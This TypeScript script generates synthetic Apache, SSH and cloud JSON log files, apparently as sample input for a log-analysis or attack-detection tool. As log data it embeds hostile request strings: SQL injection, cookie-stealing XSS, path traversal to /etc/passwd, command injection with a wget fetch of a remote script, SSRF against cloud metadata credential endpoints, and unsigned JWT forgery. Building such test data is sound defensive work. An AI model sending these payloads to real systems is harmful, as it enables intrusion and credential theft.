import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { apacheLine, benignUa, benignWebRequest, ipv4, makeRng, sshLine, urlEnc, type Rng } from './loggen';

const OUT = join(__dirname, '..', 'public', 'samples');
const START = Date.UTC(2024, 2, 5, 8, 0, 0);

function webLines(r: Rng, n: number, ips: string[], t0: number, spanMs: number) {
  return Array.from({ length: n }, () => {
    const t = t0 + Math.floor(r.next() * spanMs);
    const req = benignWebRequest(r);
    return { t, line: apacheLine({ ip: r.pick(ips), t, ...req, ua: benignUa(r, req.path) }) };
  });
}

const sorted = (xs: { t: number; line: string }[]) => xs.sort((a, b) => a.t - b.t).map((x) => x.line);

function cleanApache(): string[] {
  const r = makeRng(1001);
  const ips = Array.from({ length: 25 }, () => ipv4(r));
  return sorted(webLines(r, 200, ips, START, 3_600_000));
}

function webAttack(): string[] {
  const r = makeRng(2002);
  const ips = Array.from({ length: 25 }, () => ipv4(r));
  const out = webLines(r, 160, ips, START, 3_600_000);
  const one = (ip: string, path: string, ua: string, status = 200) => {
    const t = START + Math.floor(r.next() * 3_600_000);
    out.push({ t, line: apacheLine({ ip, t, path, status, ua }) });
  };
  const UA = 'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0';
  const sqli = ["/products?id=1' OR '1'='1", '/products?id=1 UNION SELECT username,password FROM users--', "/login?user=admin'--", '/item?id=1; DROP TABLE users', "/search?q=' AND SLEEP(5)--", '/item?id=1 AND 1=1 UNION ALL SELECT NULL,table_name FROM information_schema.tables'];
  const xss = ['/search?q=<script>alert(1)</script>', '/comment?text=<img src=x onerror=alert(document.cookie)>', '/redirect?url=javascript:alert(1)', '/profile?name=<svg onload=alert(1)>'];
  const trav = ['/download?file=../../../../etc/passwd', '/download?file=..%2f..%2f..%2fetc%2fpasswd', '/static/..%2f..%2f..%2fwindows%2fwin.ini', '/view?page=....//....//etc/passwd'];
  const cmd = ['/ping?host=8.8.8.8;cat /etc/passwd', '/ping?host=8.8.8.8|id', '/ping?host=$(whoami)', '/ping?host=x && wget http://198.51.100.5/a.sh'];
  const attackers = Array.from({ length: 6 }, () => ipv4(r));
  for (const [list, n] of [[sqli, 22], [xss, 20], [trav, 16], [cmd, 16]] as const) {
    for (let i = 0; i < n; i++) {
      const p = r.pick(list);
      one(r.pick(attackers), r.chance(0.5) ? urlEnc(p) : p, UA, r.pick([200, 403, 500]));
    }
  }
  const sqlmapIp = ipv4(r);
  for (let i = 0; i < 8; i++) one(sqlmapIp, urlEnc(`/product?id=${i}' AND (SELECT ${r.int(1000, 9999)} FROM (SELECT(SLEEP(5)))x)--`), 'sqlmap/1.7.11#stable (https://sqlmap.org)', 500);
  const niktoIp = ipv4(r);
  for (const p of ['/', '/.env', '/admin/', '/phpmyadmin/', '/cgi-bin/test.cgi', '/backup.zip', '/wp-login.php', '/server-status']) one(niktoIp, p, 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:000123)', 404);
  return sorted(out).slice(0, 250);
}

function sshLog(): string[] {
  const r = makeRng(3003);
  const out: { t: number; line: string }[] = [];
  const add = (t: number, msg: string) => out.push({ t, line: sshLine(t, msg, r.int(1000, 30000)) });
  const users = ['alice', 'bob', 'deploy', 'carol'];
  // normal sessions
  for (let i = 0; i < 36; i++) {
    const t = START + r.int(0, 3_600_000);
    const u = r.pick(users);
    const ip = `10.0.0.${r.int(2, 20)}`;
    if (r.chance(0.2)) add(t - 5000, `Failed password for ${u} from ${ip} port ${r.int(30000, 60000)} ssh2`);
    add(t, `Accepted ${r.pick(['publickey', 'password'])} for ${u} from ${ip} port ${r.int(30000, 60000)} ssh2`);
    add(t + r.int(60_000, 600_000), `Disconnected from user ${u} ${ip} port ${r.int(30000, 60000)}`);
  }
  const burst = (ip: string, t0: number, n: number, pick: () => string, gap: [number, number]) => {
    let t = t0;
    for (let i = 0; i < n; i++, t += r.int(gap[0], gap[1])) {
      const u = pick();
      add(t, `Failed password for ${['root', 'admin'].includes(u) ? '' : 'invalid user '}${u} from ${ip} port ${r.int(30000, 60000)} ssh2`);
    }
    return t;
  };
  const a = ipv4(r), b = ipv4(r), c = ipv4(r), d = ipv4(r);
  const endA = burst(a, START + 600_000, 45, () => 'root', [1000, 3000]);
  burst(b, START + 1_800_000, 25, () => 'admin', [2000, 4000]);
  const names = ['test', 'oracle', 'ubuntu', 'postgres', 'git', 'ftp', 'user', 'guest', 'pi', 'jenkins', 'www', 'mysql'];
  burst(c, START + 2_400_000, 30, () => r.pick(names), [2000, 6000]);
  burst(d, START + 3_000_000, 20, () => r.pick(names), [2000, 6000]);
  add(endA + 4000, `Accepted password for root from ${a} port ${r.int(30000, 60000)} ssh2`);
  add(endA + 120_000, `Disconnected from user root ${a} port ${r.int(30000, 60000)}`);
  return sorted(out).slice(0, 200);
}

const b64u = (o: unknown) => Buffer.from(JSON.stringify(o)).toString('base64url');
const jwtOf = (r: Rng, alg: string) => `${b64u({ alg, typ: 'JWT' })}.${b64u({ sub: `user-${r.int(100, 999)}`, iat: 1709625600 })}.${alg === 'none' ? '' : Array.from({ length: 43 }, () => 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_'[r.int(0, 63)]).join('')}`;
const rid = (r: Rng, n: number, a = 'abcdef0123456789') => Array.from({ length: n }, () => a[r.int(0, a.length - 1)]).join('');

function cloudJson(): string[] {
  const r = makeRng(4004);
  const out: { t: number; line: string }[] = [];
  const UA = 'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0';
  const users = Array.from({ length: 12 }, () => ipv4(r));
  // each event is rendered in one of three styles: Vercel (flat), Pino (nested req/res, epoch ms) or CloudWatch (JSON inside @message)
  const emit = (ip: string, method: string, path: string, status: number, extra: { authorization?: string; user?: string; msg?: string } = {}) => {
    const t = START + r.int(0, 3_600_000);
    const style = r.pick(['vercel', 'pino', 'cloudwatch'] as const);
    const msg = extra.msg ?? 'request completed';
    let o: object;
    if (style === 'vercel') o = { timestamp: t, method, path, statusCode: status, clientIp: ip, userAgent: UA, bytes: r.int(100, 9000), ...(extra.authorization ? { authorization: extra.authorization } : {}), ...(extra.user ? { user: extra.user } : {}) };
    else if (style === 'pino') o = { level: status >= 500 ? 50 : status >= 400 ? 40 : 30, time: t, req: { method, url: path, headers: { 'user-agent': UA, ...(extra.authorization ? { authorization: extra.authorization } : {}) }, remoteAddress: ip }, res: { statusCode: status }, ...(extra.user ? { user: extra.user } : {}), msg };
    else o = { '@timestamp': new Date(t).toISOString(), '@message': JSON.stringify({ ip, method, path, status, userAgent: UA, ...(extra.authorization ? { authorization: extra.authorization } : {}), ...(extra.user ? { user: extra.user } : {}), msg }) };
    out.push({ t, line: JSON.stringify(o) });
  };
  const bearer = () => `Bearer ${jwtOf(r, 'HS256')}`;
  const uuid = () => [8, 4, 4, 4, 12].map((n) => rid(r, n)).join('-');
  for (let i = 0; i < 110; i++) {
    const ip = r.pick(users);
    const x = r.next();
    if (x < 0.3) emit(ip, 'GET', `/api/items?id=${r.int(1, 500)}&sort=${r.pick(['name', 'price'])}`, 200);
    else if (x < 0.45) emit(ip, 'GET', `/auth/callback?code=${rid(r, 48, 'abcdefghijklmnopqrstuvwxyz0123456789')}&state=${rid(r, 32)}`, 302);
    else if (x < 0.65) emit(ip, 'GET', r.pick(['/api/profile', '/api/orders', '/api/me']), 200, { authorization: bearer() });
    else if (x < 0.8) emit(ip, 'GET', `/api/orders/${uuid()}`, 200);
    else if (x < 0.95) emit(ip, 'GET', r.pick([`/_next/static/chunks/main-${rid(r, 10)}.js`, `/assets/app.${rid(r, 10)}.css`]), 200);
    else emit(ip, 'POST', '/api/auth/login', 401, { user: r.pick(['ann', 'bob']), msg: 'invalid password' });
  }
  const attacker = ipv4(r);
  for (let i = 0; i < 6; i++) emit(ipv4(r), 'GET', '/api/me', 200, { authorization: `Bearer ${jwtOf(r, 'none')}` });
  const names = ['admin', 'root', 'test', 'guest', 'support', 'dev', 'oracle', 'demo'];
  for (let i = 0; i < 14; i++) emit(attacker, 'POST', '/api/auth/login', 401, { user: names[i % names.length] });
  const sqli = ["/api/items?id=1' OR '1'='1", '/api/items?id=1 UNION SELECT username,password FROM users--', "/api/search?q=' AND SLEEP(5)--"];
  const sqliIp = ipv4(r);
  for (let i = 0; i < 8; i++) emit(sqliIp, 'GET', r.pick(sqli), r.pick([200, 500]));
  const ssrf = ['/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/', '/api/proxy?target=http://localhost:8080/admin', '/api/image?url=http://127.0.0.1:6379/', '/api/fetch?url=http://metadata.google.internal/computeMetadata/v1/'];
  const ssrfIp = ipv4(r);
  for (let i = 0; i < 12; i++) emit(ssrfIp, 'GET', r.pick(ssrf), r.pick([200, 403, 500]));
  return sorted(out).slice(0, 150);
}

mkdirSync(OUT, { recursive: true });
const files: [string, string[]][] = [['clean-apache.log', cleanApache()], ['web-attack-apache.log', webAttack()], ['ssh-bruteforce.log', sshLog()], ['cloud-api-json.log', cloudJson()]];
for (const [name, lines] of files) {
  writeFileSync(join(OUT, name), lines.join('\n') + '\n');
  console.log(`${name}: ${lines.length} lines`);
}
